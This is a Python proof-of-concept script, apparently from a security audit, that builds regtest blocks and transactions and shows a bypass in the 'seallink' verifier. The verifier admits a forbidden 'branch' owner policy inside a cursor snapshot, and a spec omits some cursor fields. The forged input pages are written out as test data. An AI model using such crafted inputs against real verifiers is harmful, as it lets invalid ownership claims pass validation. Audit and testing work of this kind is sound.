#!/usr/bin/env python3
"""
PoC for H-S2-05 (Class I + Class II, HIGH; absorbs H-XM-12):
Tier-2 SPV NameHistoryCursor.at_height_snapshot Omitted from:
  1. Class I (`tools/seallink_verifier.py:2608-2615`): SPEC-01 §7 Step 9b.6 `branch` template ban!
     `verify_wire_bytes` accepts a schema-valid `seallink-tier2-name-history/1` whose
     `next_cursor.at_height_snapshot.owner_policy` has `kind == "branch"` instead of refusing `CHAIN_SCRIPT_UNSUPPORTED`!
  2. Class II (`PROFILE-artifact-v1.md §3:68,70`): `at_height_snapshot` (and L70 `last_block_hash`) omitted from
     the normative `page.next_cursor` equality contract, defended only in `tools/seallink_verifier.py:15218,15226`.
"""
from __future__ import annotations

from pathlib import Path
import struct
import sys

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

REGTEST_NBITS = 0x207FFFFF


def _mine_header(ver: int, prev_hash_le: bytes, merkle_root_le: bytes, ntime: int) -> tuple[bytes, bytes]:
    target = sl.bits_to_target(REGTEST_NBITS)
    prefix = struct.pack("<I", ver) + prev_hash_le + merkle_root_le + struct.pack("<II", ntime, REGTEST_NBITS)
    for nonce in range(1000000):
        hdr = prefix + struct.pack("<I", nonce)
        h_le = sl.dsha256(hdr)
        if int.from_bytes(h_le, "little") <= target:
            return hdr, h_le
    raise RuntimeError("failed to mine regtest header")


def _der_u(val: int) -> bytes:
    b = val.to_bytes((val.bit_length() + 7) // 8 or 1, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def _sign_ecdsa_der(z32: bytes, sk_b: bytes, sht: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc-ecdsa:" + sk_b + z32), "big") % (sl._N - 1) + 1
    r_pt = sl._point_mul(sl._G, k_i)
    assert r_pt is not None
    rv = r_pt[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    if sv_i > sl._N // 2:
        sv_i = sl._N - sv_i
    body = _der_u(rv) + _der_u(sv_i)
    return b"\x30" + bytes([len(body)]) + body + bytes([sht])


def _build_raw_tx(ver: int, vins: list[tuple[bytes, int, bytes, int, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ss_b, seq_i, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ss_b)) + ss_b + struct.pack("<I", seq_i))
    out.extend(sl._encode_varint(len(vouts)))
    for val_s, spk_b in vouts:
        out.extend(struct.pack("<Q", val_s) + sl._encode_varint(len(spk_b)) + spk_b)
    if has_w:
        for *_, w_i in vins:
            out.extend(sl._encode_varint(len(w_i)))
            for it_w in w_i:
                out.extend(sl._encode_varint(len(it_w)) + it_w)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def _sign_p2wpkh(utx: dict, sk: bytes, pk_hex: str) -> list[bytes]:
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_hex)) + b"\x88\xac"
    sh = sl.compute_bip143_sighash(utx, 0, sc, 1000, 0x01)
    return [_sign_ecdsa_der(sh, sk, 0x01), bytes.fromhex(pk_hex)]


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"

    t0 = 1700000000
    gen_hdr, gen_le = _mine_header(1, b"\x00" * 32, sl.dsha256(b"gen-h-s2-05"), t0)
    gen_hex = gen_le[::-1].hex()

    sk1 = sl.sha256(b"h-s2-05-sk1")
    pk1 = sl.compressed_pubkey(sk1)
    pol1 = {"kind": "key", "pk": pk1}
    spk1, _ = sl.compile_script_policy(pol1)

    pks_br = sorted([
        sl.compressed_pubkey(sl.sha256(b"h-s2-05-bra")),
        sl.compressed_pubkey(sl.sha256(b"h-s2-05-brb")),
    ])
    branch_pol = {"kind": "branch", "template": "either_of_2", "keys": {"a": pks_br[0], "b": pks_br[1]}}

    # Build a registrar-funded OP_NAME_FIRSTUPDATE at h=1 (writer_verified = False!)
    sk_reg = sl.sha256(b"h-s2-05-reg")
    pk_reg = sl.compressed_pubkey(sk_reg)
    spk_reg, _ = sl.compile_script_policy({"kind": "key", "pk": pk_reg})
    name = "id/snap-test"
    rand = sl.sha256(b"h-s2-05-rand")[:20]
    prev_new_raw = _build_raw_tx(
        0x7100, [(b"\x55" * 32, 0, b"", 0xFFFFFFFF, [])],
        [(1000, sl.encode_name_output("NAME_NEW", spk_reg, hash20=sl.hash160(rand + name.encode())))],
    )
    prev_t = sl.parse_raw_tx(prev_new_raw)
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=name.encode(), rand=rand, value=b"{}")
    utx = sl.parse_raw_tx(_build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, [])], [(1000, fu_spk)]))
    fu_raw = _build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, _sign_p2wpkh(utx, sk_reg, pk_reg))], [(1000, fu_spk)])
    fu_t = sl.parse_raw_tx(fu_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + fu_t["wtxid_le"]) + w_res)
    cb_raw = _build_raw_tx(1, [(b"\x00" * 32, 0xFFFFFFFF, b"\x01\x01", 0xFFFFFFFF, [w_res])], [(5000, b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)])
    cb_t = sl.parse_raw_tx(cb_raw)
    h1_hdr, h1_le = _mine_header(0x00010004, gen_le, sl.dsha256(cb_t["txid_le"] + fu_t["txid_le"]), t0 + 600)
    h2_hdr, h2_le = _mine_header(0x00010004, h1_le, sl.dsha256(b"b2-05"), t0 + 1200)

    pf_fu = {
        "block_hash": h1_le[::-1].hex(),
        "block_header_hex": h1_hdr.hex(),
        "block_height": 1,
        "coinbase_merkle_branch": [fu_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_new_raw.hex(),
        "tx_hex": fu_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [fu_t["wtxid"]],
    }

    base_nc = {
        "name": name,
        "registration": {"txid": fu_t["txid"], "vout": 0},
        "txid": fu_t["txid"],
        "vout": 0,
        "height": 1,
        "owner_policy": pol1,
        "registration_height": 1,
        "h_seg": 1,
        "last_block_hash": h1_le[::-1].hex(),
        "last_tx_index": 1,
        "entries_seen": 1,
        "writer_verified": False,
        "tip_value_validated": False,
        "custody_broken": False,
    }
    base_page = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": gen_hex,
        "name": name,
        "registration": {"txid": fu_t["txid"], "vout": 0},
        "limit": 10,
        "has_more": True,
        "headers": [
            {"height": 0, "header_hex": gen_hdr.hex()},
            {"height": 1, "header_hex": h1_hdr.hex()},
            {"height": 2, "header_hex": h2_hdr.hex()},
        ],
        "updates": [pf_fu],
    }

    v = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=gen_hex,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )

    # =========================================================================
    # PART 1 (CLASS I EXPLOIT): Step 9b.6 branch ban bypassed via
    # next_cursor.at_height_snapshot.owner_policy (tools/seallink_verifier.py:2608-2615)!
    # =========================================================================
    page_branch_snap = {
        **base_page,
        "next_cursor": {
            **base_nc,
            "at_height_snapshot": {
                "at_height": 1,
                "height": 1,
                "owner_policy": branch_pol,  # FORBIDDEN branch template in Tier-2 SPV!
                "writer_verified": False,
                "tip_value_validated": False,
                "custody_broken": False,
            },
        },
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page_branch_snap, require_jsonschema=True) is None
    # Positive exploit assertion: verify_wire_bytes ADMITS the forbidden branch policy at Step 9b.6!
    ok_wire, res_wire = v.verify_wire_bytes(sl.jcs_encode(page_branch_snap), max_bytes_override=4194304)
    assert ok_wire is True, f"Expected Class I Step 9b.6 bypass (True), got {(ok_wire, res_wire)}"

    # Negative control: identical branch policy in next_cursor.owner_policy IS rejected CHAIN_SCRIPT_UNSUPPORTED
    page_branch_nc = {**base_page, "next_cursor": {**base_nc, "owner_policy": branch_pol}}
    ok_ctrl, code_ctrl = v.verify_wire_bytes(sl.jcs_encode(page_branch_nc), max_bytes_override=4194304)
    assert (ok_ctrl, code_ctrl) == (False, "CHAIN_SCRIPT_UNSUPPORTED"), (
        f"Negative control failed: {(ok_ctrl, code_ctrl)}"
    )

    # =========================================================================
    # PART 2 (CLASS II SPEC GAP): Forged next_cursor.at_height_snapshot &
    # tampered next_cursor.last_block_hash omitted from PROFILE-artifact-v1 §3:68,70
    # =========================================================================
    page_forged_snap = {
        **base_page,
        "next_cursor": {
            **base_nc,
            "at_height_snapshot": {
                "at_height": 1,
                "height": 1,
                "owner_policy": pol1,
                "writer_verified": True,      # FORGED! Actual registrar-funded h=1 has writer_verified=False!
                "tip_value_validated": True,  # FORGED!
                "custody_broken": False,
            },
        },
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page_forged_snap, require_jsonschema=True) is None
    # Reference code (L15226) catches it via undocumented check -> TICKET_PROOF_INVALID
    res_f = v.verify_tier2_name_history_page(page_forged_snap, pol1, at_height=1)
    assert res_f.verdict == "REFUSE" and res_f.refusal_code == "TICKET_PROOF_INVALID"

    # Negative control: honest snapshot (writer_verified=False, tip_value_validated=False) ADMITS!
    page_honest_snap = {
        **base_page,
        "next_cursor": {
            **base_nc,
            "at_height_snapshot": {
                "at_height": 1,
                "height": 1,
                "owner_policy": pol1,
                "writer_verified": False,
                "tip_value_validated": False,
                "custody_broken": False,
            },
        },
    }
    res_ok = v.verify_tier2_name_history_page(page_honest_snap, pol1, at_height=1)
    assert res_ok.verdict == "ADMIT", f"Honest negative control failed: {res_ok}"

    print("PASS H-S2-05 (Class I + Class II, HIGH): Confirmed Class I Step 9b.6 branch-ban bypass on next_cursor.at_height_snapshot.owner_policy (L2608-2615) + Class II PROFILE-artifact-v1 §3:68,70 omission.")


if __name__ == "__main__":
    main()
